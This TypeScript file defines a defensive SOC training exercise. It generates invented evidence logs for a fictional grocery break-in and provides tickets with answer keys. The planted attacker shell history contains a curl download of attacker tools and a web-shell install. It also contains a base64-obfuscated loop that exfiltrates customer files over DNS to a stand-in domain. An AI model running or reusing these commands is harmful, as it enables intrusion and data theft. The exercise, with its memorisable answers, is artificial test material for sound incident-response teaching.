import type { Project } from './types'

// SOC night shift at Kestrel Foods, an invented online grocery. The evidence below is generated the same way
// every time (seeded), so answers never change. scripts/check_projects.ts proves each ticket can be solved
// in the lab terminal with its `solve` command.

const ATTACKER = '203.0.113.77'
const SCANNER = '198.51.100.140'
const STAGING = '198.51.100.9'
const WEB01 = '10.0.2.10'
const EXFIL = 'cdn-sync.example'
const EXFIL_QUERIES = 214

function rng(seed: number) {
  return () => {
    seed |= 0; seed = (seed + 0x6d2b79f5) | 0
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed)
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296
  }
}
const r = rng(20261211)
const pick = <T,>(xs: T[]) => xs[Math.floor(r() * xs.length)]
const int = (a: number, b: number) => a + Math.floor(r() * (b - a + 1))
const pad = (n: number) => String(n).padStart(2, '0')
// seconds since midnight -> HH:MM:SS
const hms = (s: number) => `${pad(Math.floor(s / 3600))}:${pad(Math.floor(s / 60) % 60)}:${pad(s % 60)}`
const at = (h: number, m: number, s = 0) => h * 3600 + m * 60 + s

// ---------------------------------------------------------------- /evidence/web-01/auth.log
function authLog(): string {
  const ev: [number, string][] = []
  let pid = 1800
  const sshd = (t: number, msg: string) => ev.push([t, `Dec 11 ${hms(t)} web-01 sshd[${pid++}]: ${msg}`])
  const users = ['root', 'admin', 'ubuntu', 'test', 'oracle', 'git', 'postgres', 'support', 'user', 'deploy', 'ftpuser', 'pi']
  const fail = (t: number, user: string, ip: string) => {
    const invalid = !['root', 'deploy', 'ravi', 'meera'].includes(user)
    sshd(t, `Failed password for ${invalid ? 'invalid user ' : ''}${user} from ${ip} port ${int(32768, 60999)} ssh2`)
    if (r() < 0.3) sshd(t + 1, `Disconnected from ${invalid ? 'invalid' : 'authenticating'} user ${user} ${ip} port ${int(32768, 60999)} [preauth]`)
  }
  // an internet scanner, early in the evening
  for (let i = 0, t = at(20, 10); i < 58; i++, t += int(15, 40)) fail(t, pick(users), SCANNER)
  // the brute force that matters
  for (let i = 0, t = at(21, 2, 17); i < 312; i++, t += int(8, 26)) fail(t, i % 9 === 4 ? 'deploy' : pick(users), ATTACKER)
  // staff: a typo, then in
  for (let i = 0; i < 3; i++) fail(at(20, 31, 5 + i * 9), 'meera', '10.0.4.22')
  sshd(at(20, 31, 40), 'Accepted password for meera from 10.0.4.22 port 50412 ssh2')
  sshd(at(21, 45, 2), 'Accepted publickey for ravi from 10.0.4.15 port 52210 ssh2: ED25519 SHA256:q2V9mGxk0Lr3Wc8u1T4yZpA7sNnE5bHdJfKiOaXwQeM')
  // the attacker gets in, twice
  sshd(at(22, 41, 9), `Accepted password for deploy from ${ATTACKER} port 40112 ssh2`)
  ev.push([at(22, 41, 9), `Dec 11 22:41:09 web-01 systemd-logind[612]: New session 88 of user deploy.`])
  sshd(at(22, 58, 30), `Accepted password for deploy from ${ATTACKER} port 40871 ssh2`)
  ev.push([at(22, 58, 30), `Dec 11 22:58:30 web-01 systemd-logind[612]: New session 91 of user deploy.`])
  // background noise
  for (let t = at(20, 17, 1); t < at(23, 59); t += 3600) {
    ev.push([t, `Dec 11 ${hms(t)} web-01 CRON[${pid++}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`])
    ev.push([t + 1, `Dec 11 ${hms(t + 1)} web-01 CRON[${pid - 1}]: pam_unix(cron:session): session closed for user root`])
  }
  ev.push([at(23, 30, 12), `Dec 11 23:30:12 web-01 sudo: ravi : TTY=pts/1 ; PWD=/home/ravi ; USER=root ; COMMAND=/usr/bin/systemctl reload nginx`])
  return ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

// ---------------------------------------------------------------- /evidence/web-01/nginx/access.log
function accessLog(): string {
  const ev: [number, string][] = []
  const ua = ['Mozilla/5.0 (Linux; Android 14; SM-A546E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1',
    'KestrelApp/4.2 (Android)']
  const pages = ['/', '/products/rice-5kg', '/products/toor-dal-1kg', '/products/sunflower-oil-1l', '/products/atta-10kg', '/cart', '/checkout', '/search?q=paneer', '/search?q=milk', '/offers', '/account/orders']
  const line = (t: number, ip: string, req: string, status: number, size: number, agent: string, ref = '-') =>
    ev.push([t, `${ip} - - [11/Dec/2026:${hms(t)} +0530] "${req}" ${status} ${size} "${ref}" "${agent}"`])
  const customers = Array.from({ length: 60 }, () => (r() < 0.5 ? `192.0.2.${int(2, 250)}` : `198.51.100.${int(20, 120)}`))
  for (let t = at(20, 0); t < at(23, 59); t += int(6, 22)) {
    const ip = pick(customers), a = pick(ua), p = pick(pages)
    line(t, ip, `GET ${p} HTTP/1.1`, 200, int(3200, 18000), a)
    if (r() < 0.5) line(t + 1, ip, `GET /static/js/app.${pick(['3f9c1a', '3f9c1a', '77b2e0'])}.js HTTP/1.1`, 200, 184211, a, `https://shop.kestrelfoods.example${p}`)
    if (r() < 0.3) line(t + 1, ip, `GET /uploads/img/p${int(100, 980)}.webp HTTP/1.1`, 200, int(9000, 60000), a, `https://shop.kestrelfoods.example${p}`)
    if (p === '/checkout' && r() < 0.6) line(t + 4, ip, 'POST /api/orders HTTP/1.1', 201, 412, a, 'https://shop.kestrelfoods.example/checkout')
  }
  // the internet scanner probes for common files; all 404
  const probes = ['/wp-login.php', '/.env', '/phpmyadmin/', '/.git/config', '/admin.php', '/xmlrpc.php', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/config.php.bak']
  for (let i = 0, t = at(20, 44); i < probes.length * 3; i++, t += int(1, 4)) line(t, SCANNER, `GET ${probes[i % probes.length]} HTTP/1.1`, 404, 153, 'Mozilla/5.0 zgrab/0.x')
  // the web shell, used after the SSH break-in
  const shell = (t: number, cmd: string, size: number) => line(t, ATTACKER, `GET /uploads/img/thumb.php?c=${cmd} HTTP/1.1`, 200, size, 'curl/8.5.0')
  shell(at(22, 52, 3), 'id', 54)
  shell(at(22, 52, 20), 'whoami', 9)
  shell(at(22, 53, 2), 'ls+-la+%2Fsrv%2Fshop%2Fexports', 911)
  shell(at(22, 55, 41), 'cat+%2Fsrv%2Fshop%2F.env', 388)
  shell(at(23, 1, 15), 'ps+aux', 6120)
  return ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

// ---------------------------------------------------------------- /evidence/web-01/home/deploy/.bash_history
const HISTORY = [
  'whoami', 'id', 'uname -a', 'cat /etc/os-release', 'ls -la /srv/shop', 'ls -la /srv/shop/exports',
  `curl -s http://${STAGING}/k.tar.gz -o /tmp/.k.tgz`,
  'mkdir /tmp/.k && tar xzf /tmp/.k.tgz -C /tmp/.k',
  'cp /tmp/.k/thumb.php /srv/shop/public/uploads/img/thumb.php',
  'mkdir -p /tmp/.q',
  // base64 of: for f in /srv/shop/exports/*.csv; do split -b 30 "$f" /tmp/.q/; for c in /tmp/.q/*; do dig +short "$(xxd -p "$c" | tr -d "\n").t.cdn-sync.example" @10.0.0.2 >/dev/null; done; done
  'echo Zm9yIGYgaW4gL3Nydi9zaG9wL2V4cG9ydHMvKi5jc3Y7IGRvIHNwbGl0IC1iIDMwICIkZiIgL3RtcC8ucS87IGZvciBjIGluIC90bXAvLnEvKjsgZG8gZGlnICtzaG9ydCAiJCh4eGQgLXAgIiRjIiB8IHRyIC1kICJcbiIpLnQuY2RuLXN5bmMuZXhhbXBsZSIgQDEwLjAuMC4yID4vZGV2L251bGw7IGRvbmU7IGRvbmU= | base64 -d | bash',
  'rm -rf /tmp/.q /tmp/.k.tgz',
  'unset HISTFILE',
].join('\n') + '\n'

// ---------------------------------------------------------------- /evidence/dns/resolver.log
function resolverLog(): string {
  const ev: [number, string][] = []
  const clients = ['10.0.1.11', '10.0.1.12', '10.0.4.15', '10.0.4.22', '10.0.3.7', WEB01]
  const normal = ['api.payments.example', 'cdn.kestrelfoods.example', 'shop.kestrelfoods.example', 'time.example', 'updates.example', 'mail.kestrelfoods.example', 'maps.example', 'sms-gateway.example']
  const q = (t: number, client: string, name: string, type = 'A') => {
    const ms = String(int(0, 999)).padStart(3, '0')
    ev.push([t, `11-Dec-2026 ${hms(t)}.${ms} client ${client}#${int(30000, 60999)} (${name}): query: ${name} IN ${type} + (10.0.0.2)`])
  }
  for (let t = at(20, 0); t < at(23, 59); t += int(4, 14)) q(t, pick(clients), pick(normal), r() < 0.15 ? 'AAAA' : 'A')
  // exfiltration: 30-byte chunks of a customer export, hex encoded, from web-01 only
  const rows = ['order_id,name,phone,city,total', '880142,Anita R,+91-XXXXX-11021,Bengaluru,1249.00', '880143,Farhan K,+91-XXXXX-11577,Mysuru,312.50', '880144,Lakshmi S,+91-XXXXX-12930,Hubballi,2088.00']
  let data = rows.join('\n')
  while (data.length < EXFIL_QUERIES * 30) data += `\n${880145 + Math.floor(data.length / 60)},Customer ${int(10, 99)},+91-XXXXX-${int(10000, 99999)},${pick(['Bengaluru', 'Mysuru', 'Mangaluru', 'Hubballi'])},${int(100, 4000)}.00`
  const hex = (s: string) => [...s].map((c) => c.charCodeAt(0).toString(16).padStart(2, '0')).join('')
  for (let i = 0, t = at(23, 2, 14); i < EXFIL_QUERIES; i++, t += int(1, 3)) q(t, WEB01, `${hex(data.slice(i * 30, i * 30 + 30))}.t.${EXFIL}`)
  // a decoy: the same registered domain appears once from a laptop clicking a link in a phishing test
  q(at(21, 12, 40), '10.0.4.15', `www.${EXFIL}`)
  return ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

const README = `KESTREL FOODS SECURITY OPERATIONS - analyst workstation (read-only lab)

Shift: Friday 11 December 2026, 20:00-00:00 IST.
Evidence collected for you is under /evidence:

  /evidence/web-01/auth.log              SSH and login events from the shop web server
  /evidence/web-01/nginx/access.log      web requests to shop.kestrelfoods.example
  /evidence/web-01/home/deploy/          the deploy account's home folder
  /evidence/dns/resolver.log             queries seen by the internal DNS resolver (10.0.0.2)

Hosts:  web-01 = ${WEB01} (shop web server)   resolver = 10.0.0.2
Staff:  ravi (10.0.4.15), meera (10.0.4.22) are on-call engineers.

Type help to see the commands. Tickets are in the panel on the left.
Everything here is a training lab: the company, people, addresses and domains are invented.
`

const PLAYBOOK = `SSH BRUTE-FORCE PLAYBOOK (short version)
1. Who is attacking? Count failed logins per source address.
2. Did they get in? Look for "Accepted" from the same source. Note the account and the time.
3. If they got in: what did they run? Check shell history, new files, outbound connections.
4. Scope: other hosts, other logs (web, DNS, proxy) for the same address or domain.
5. Contain before you clean: isolate, preserve evidence, disable the account, block indicators.
`

export const SOC_NIGHT_SHIFT: Project = {
  id: 'soc-night-shift',
  field: 'cyber',
  category: 'defence',
  reportName: 'Incident report',
  date: 'Fri Dec 11 23:58:02 IST 2026',
  where: {
    who: 'SOC analysts (L1 and L2) in a company\'s own security team or at a managed security service provider (MSSP) watching many clients\' logs around the clock.',
    when: 'Every shift: an alert fires in the SIEM, and the analyst decides whether it is noise or an intrusion, then scopes it and hands containment to the incident lead.',
    why: [
      'Brute-force alerts are among the most common in any SOC, and most are harmless scanners; the job is to spot the one that succeeded.',
      'Fast triage shrinks the time between break-in and containment, which decides how much data is lost.',
      'Personal data leaks trigger legal duties (India\'s Digital Personal Data Protection Act 2023, CERT-In\'s 6-hour reporting direction), so the timeline and data volume you build feed straight into those reports.',
    ],
  },
  role: 'SOC Analyst',
  title: 'Night shift: the shop server alert',
  company: 'Kestrel Foods',
  summary: 'An SSH brute-force alert fires on the online shop. Work the tickets in a company terminal: find the attacker, prove whether they got in, trace what they did and stop the data leaving.',
  minutes: 60,
  premium: true,
  host: 'soc-ws-03',
  user: 'analyst',
  brief: [
    'You are the night-shift SOC analyst at Kestrel Foods, an online grocery with about 40,000 customers in Karnataka. At 22:47 the SIEM raised "SSH brute force against web-01". The team lead has opened tickets for you.',
    'You have a read-only analyst terminal with the evidence already collected. Work through the tickets in order: each answer unlocks the next, just as each finding shapes the next question in a real investigation.',
    'When you finish, you get an incident report built from your own answers that you can copy into your notes or GitHub.',
  ],
  team: [
    { name: 'Meghna', role: 'SOC lead' },
    { name: 'Ravi', role: 'On-call engineer' },
  ],
  files: {
    '/home/analyst/README.txt': README,
    '/home/analyst/playbooks/ssh-bruteforce.txt': PLAYBOOK,
    '/evidence/web-01/auth.log': authLog(),
    '/evidence/web-01/nginx/access.log': accessLog(),
    '/evidence/web-01/home/deploy/.bash_history': HISTORY,
    '/evidence/dns/resolver.log': resolverLog(),
  },
  tickets: [
    {
      id: 'SEC-101', level: 'Easy', from: 'Meghna (SOC lead)', title: 'Who is hammering web-01?',
      body: ['The SIEM says web-01 is under SSH brute force. Before we block anything I want the source address doing most of the failed logins.', 'Evidence: /evidence/web-01/auth.log'],
      answer: { kind: 'text', placeholder: 'IP address', accept: [ATTACKER],
        near: [{ answer: SCANNER, says: 'That address did fail logins, but count them all: another source has far more.' }, { answer: '10.0.4.22', says: 'That is Meera, an engineer who mistyped her password three times. Look for an outside address.' }] },
      hints: ['Failed SSH logins are lines containing "Failed password". Start with: grep "Failed password" /evidence/web-01/auth.log | head',
        'The address follows the word "from". grep -oE "from [0-9.]+" prints just that part of each line.',
        'Count per address: grep "Failed password" /evidence/web-01/auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -nr | head'],
      solve: 'grep "Failed password" /evidence/web-01/auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -nr | head -1',
      review: 'Good. Counting by source with sort | uniq -c | sort -nr is the first move on almost any log. Note that the "invalid user" lines have extra words, so picking a fixed field number with awk would have given wrong answers on some lines; matching "from <ip>" avoids that.',
      report: 'Brute force against SSH on web-01 came mainly from {answer}.',
    },
    {
      id: 'SEC-102', level: 'Easy', from: 'Meghna (SOC lead)', title: 'Did they get in?',
      body: ['Failed logins are noise until one succeeds. Did any login from that address succeed? Which account did it use?'],
      answer: { kind: 'text', placeholder: 'account name', accept: ['deploy'],
        near: [{ answer: 'ravi', says: 'Ravi logged in from 10.0.4.15 with his key: that is our engineer. Check logins from the attacker\'s address only.' }, { answer: 'meera', says: 'Meera logged in from the office network. Check logins from the attacker\'s address only.' }, { answer: 'root', says: 'They tried root many times, but did root ever succeed?' }] },
      hints: ['Successful SSH logins say "Accepted".', `Combine two filters: grep "Accepted" /evidence/web-01/auth.log | grep ${ATTACKER}`],
      solve: `grep "Accepted" /evidence/web-01/auth.log | grep ${ATTACKER}`,
      review: 'Right, and this changes everything: we now have a compromised account, not just a noisy scanner. The deploy account used a password that was guessable after about a hundred tries. Service accounts should use keys only, with password login switched off in sshd_config.',
      report: 'The attacker logged in successfully as the "{answer}" account using a guessed password.',
    },
    {
      id: 'SEC-103', level: 'Easy', from: 'Meghna (SOC lead)', title: 'When did it start?',
      body: ['I need the time of the attacker\'s FIRST successful login for the timeline. Format HH:MM:SS.'],
      answer: { kind: 'text', placeholder: 'HH:MM:SS', accept: ['22:41:09'],
        near: [{ answer: '22:58:30', says: 'That is their second login. The question asks for the first.' }, { answer: '21:02:17', says: 'That is when the failures started. When did the first login succeed?' }] },
      hints: ['You already have the right lines from the last ticket. Logs are in time order, so the first match is the earliest.', 'Add | head -1 to the end of your last command.'],
      solve: `grep "Accepted" /evidence/web-01/auth.log | grep ${ATTACKER} | head -1`,
      review: 'Good: 22:41:09, six minutes before the alert reached us. That gap is normal: the SIEM fired on the pattern of failures, not the success. A rule that alerts on "success after many failures from one source" would have caught the login itself.',
      report: 'First successful login: 22:41:09 IST (second session at 22:58:30). The SIEM alert followed at 22:47.',
    },
    {
      id: 'SEC-104', level: 'Medium', from: 'Ravi (on-call engineer)', title: 'What did they download?',
      body: ['I pulled the deploy account\'s shell history from web-01: /evidence/web-01/home/deploy/.bash_history', 'Something was downloaded onto the server. From which IP address? I want to block it at the firewall.'],
      answer: { kind: 'text', placeholder: 'IP address', accept: [STAGING],
        near: [{ answer: ATTACKER, says: 'That is where the attacker logged in from. The download came from a different server.' }] },
      hints: ['cat the history file and read it top to bottom: it is the attacker\'s session, in order.', 'Downloads usually use curl or wget: grep -E "curl|wget" /evidence/web-01/home/deploy/.bash_history'],
      solve: 'grep -E "curl|wget" /evidence/web-01/home/deploy/.bash_history',
      review: 'Yes. Note the attacker used a different server to host their tools than the one they attacked from: blocking one address is never the whole answer. The history also shows they copied thumb.php into the shop\'s uploads folder. Keep that in mind.',
      report: 'The attacker downloaded a tool archive from {answer} to /tmp/.k.tgz and copied thumb.php into the shop\'s public uploads folder.',
    },
    {
      id: 'SEC-105', level: 'Medium', from: 'Ravi (on-call engineer)', title: 'The scrambled command',
      body: ['One line in that history is just a long block of letters piped into base64 -d | bash. They hid a command. Decode it (do NOT run it).', 'Which domain was it sending data to?'],
      answer: { kind: 'text', placeholder: 'domain name', accept: [EXFIL, `t.${EXFIL}`],
        near: [{ answer: '10.0.0.2', says: 'That is our own DNS resolver, which the command used. Which domain name do the queries end with?' }] },
      hints: ['Copy only the base64 part (between echo and the first |) and pipe it into base64 -d.', 'grep "base64" /evidence/web-01/home/deploy/.bash_history | cut -d " " -f 2 | base64 -d'],
      solve: 'grep "base64" /evidence/web-01/home/deploy/.bash_history | cut -d " " -f 2 | base64 -d',
      review: 'Exactly. The loop splits every file in /srv/shop/exports into 30-byte pieces, hex-encodes each piece and looks it up as a subdomain of cdn-sync.example. Our resolver forwards those lookups to the attacker\'s name server, so the data leaves inside DNS, which many firewalls allow without checks. That is DNS tunnelling for exfiltration.',
      report: 'A base64-hidden loop exfiltrated /srv/shop/exports/*.csv as hex-encoded DNS lookups under {answer}.',
    },
    {
      id: 'SEC-106', level: 'Medium', from: 'Meghna (SOC lead)', title: 'How much left the building?',
      body: ['Check our DNS resolver log: /evidence/dns/resolver.log', 'How many queries did web-01 (10.0.2.10) send for that domain? Each one carried 30 bytes, so this tells legal how much customer data was exposed.'],
      answer: { kind: 'text', placeholder: 'a number', accept: [String(EXFIL_QUERIES)],
        near: [{ answer: String(EXFIL_QUERIES + 1), says: 'Close. One of those lines is from a different machine. Count only web-01\'s queries.' }] },
      hints: ['grep -c counts matching lines instead of printing them.', `Filter by domain, then by client: grep "${EXFIL}" /evidence/dns/resolver.log | grep -c "client ${WEB01}#"`],
      solve: `grep "${EXFIL}" /evidence/dns/resolver.log | grep -c "client ${WEB01}#"`,
      review: `${EXFIL_QUERIES} queries x 30 bytes is about 6.4 KB: the header and roughly a hundred customer rows with names and phone numbers. Small, but it is personal data, so legal and the data protection officer must hear about it tonight to decide who has to be notified under India's data protection law. Catching the long hex subdomains earlier would have needed a detection on query length or entropy.`,
      report: `web-01 sent ${EXFIL_QUERIES} exfiltration queries (about 6.4 KB of customer export data: names, phone numbers, cities, order totals).`,
    },
    {
      id: 'SEC-107', level: 'Hard', from: 'Ravi (on-call engineer)', title: 'Is there a back door?',
      body: ['If they copied a PHP file into the public uploads folder, they can come back through the website even after we reset the password.', 'Find the web shell in /evidence/web-01/nginx/access.log. What is its URL path (no query string)?'],
      answer: { kind: 'text', placeholder: '/path/to/file.php', accept: ['/uploads/img/thumb.php', 'uploads/img/thumb.php'],
        near: [{ answer: '/wp-login.php', says: 'That was a scanner probing, and it got 404 Not Found. Look for a .php file that answered 200 OK.' }, { answer: '/uploads/img/thumb.php?c=id', says: 'Nearly: give the path only, without the ?c=... query string.' }] },
      hints: ['A shop of images and pages should not serve .php files from an uploads folder. grep "\\.php" access.log shows every PHP request.', 'Most of those are 404s from a scanner. Remove them: grep "\\.php" /evidence/web-01/nginx/access.log | grep -v "\\" 404 "'],
      solve: 'grep "\\.php" /evidence/web-01/nginx/access.log | grep -v "\\" 404 "',
      review: 'That is the persistence. Each ?c= parameter is a command run on the server as the web user: id, whoami, listing the exports folder and reading the shop\'s .env file, which holds database and payment API secrets. All of those secrets must now be rotated, not just the deploy password. Uploads folders should never execute scripts: the web server config must refuse PHP there.',
      report: 'A web shell at {answer} was used from the attacker\'s address to run commands, including reading /srv/shop/.env (application secrets).',
    },
    {
      id: 'SEC-108', level: 'Hard', from: 'Meghna (SOC lead)', title: 'What do we do first?',
      body: ['It is 23:55. The attacker has a password, a web shell and a DNS tunnel. Ravi wants to start deleting their files. What is the right first move?'],
      answer: { kind: 'choice', options: [
        { text: 'Delete thumb.php and the files in /tmp right away, then reboot web-01.', why: 'Deleting first destroys evidence you need to scope the breach, and the attacker still has the password and secrets. Rebooting also wipes memory evidence.' },
        { text: 'Isolate web-01 from the network (keep it running), preserve evidence, disable the deploy account, block the attacker\'s addresses and the exfiltration domain, then rotate every secret in .env.', right: true, why: 'Contain first, preserve evidence, then eradicate. Isolation stops both the web shell and the DNS tunnel at once while keeping memory and disk for forensics. The leaked secrets must be rotated because the attacker read them.' },
        { text: 'Block 203.0.113.77 at the firewall and keep watching; nothing else is needed tonight.', why: 'The attacker already used a second server for their tools, owns a working password and the web shell, and has read the application secrets. Blocking one address leaves every other door open.' },
        { text: 'Email the deploy account\'s owner and ask whether they logged in tonight.', why: 'Worth asking later, but the logs already prove it was the attacker, and waiting for a reply leaves the data leaking.' },
      ] },
      hints: ['Think "contain, preserve, eradicate, recover", in that order.', 'Which option stops all three of the attacker\'s routes at once without destroying evidence?'],
      review: 'This is the classic incident-handling order from NIST SP 800-61 (containment, then eradication, then recovery, preserving evidence throughout); Revision 3 (2025) keeps these steps inside the Respond and Recover functions of the NIST Cybersecurity Framework 2.0. In the morning: rebuild web-01 from a clean image rather than cleaning it, rotate all secrets, switch SSH to keys only, block PHP in uploads, add a detection for long DNS subdomains, and send the breach notification with legal.',
      report: 'Containment: isolate web-01 while keeping it running for forensics, disable the deploy account, block the attacker\'s addresses and the exfiltration domain, rotate all secrets from .env, and rebuild web-01 from a clean image.',
    },
  ],
  skills: [
    { label: 'Catch an SSH brute-force attack (challenge)', href: '#c-brute-force-detector' },
    { label: 'Find the data leaving over DNS (investigation)', href: '#c-dns-exfil-hunt' },
    { label: 'Spot DNS tunnelling by entropy (challenge)', href: '#c-cyber-dns-tunnel-entropy' },
    { label: 'Base64 by hand (challenge)', href: '#c-cyber-base64-by-hand' },
    { label: 'Glossary: indicator of compromise', href: '#term-ioc' },
  ],
  debrief: [
    'Every step here used the same few tools: grep to filter, cut/awk to pick a column, sort | uniq -c to count. Real SOC tools (Splunk, Sentinel, Elastic) do the same thing with a query language, so these habits carry straight over.',
    'The investigation moved from one log to the next because each answer pointed somewhere new: auth log, then shell history, then DNS, then the web log. That is how real incidents unfold.',
    'The root causes were small and common: a password on a service account that allowed SSH passwords, an uploads folder that executed scripts, and no detection for unusual DNS lookups.',
  ],
  refs: [
    { label: 'NIST SP 800-61 Rev. 3: Incident Response Recommendations (2025)', url: 'https://csrc.nist.gov/pubs/sp/800/61/r3/final' },
    { label: 'MITRE ATT&CK T1110: Brute Force', url: 'https://attack.mitre.org/techniques/T1110/' },
    { label: 'MITRE ATT&CK T1505.003: Web Shell', url: 'https://attack.mitre.org/techniques/T1505/003/' },
    { label: 'MITRE ATT&CK T1048: Exfiltration Over Alternative Protocol', url: 'https://attack.mitre.org/techniques/T1048/' },
    { label: 'RFC 5737: IPv4 address blocks reserved for documentation', url: 'https://www.rfc-editor.org/rfc/rfc5737' },
  ],
}
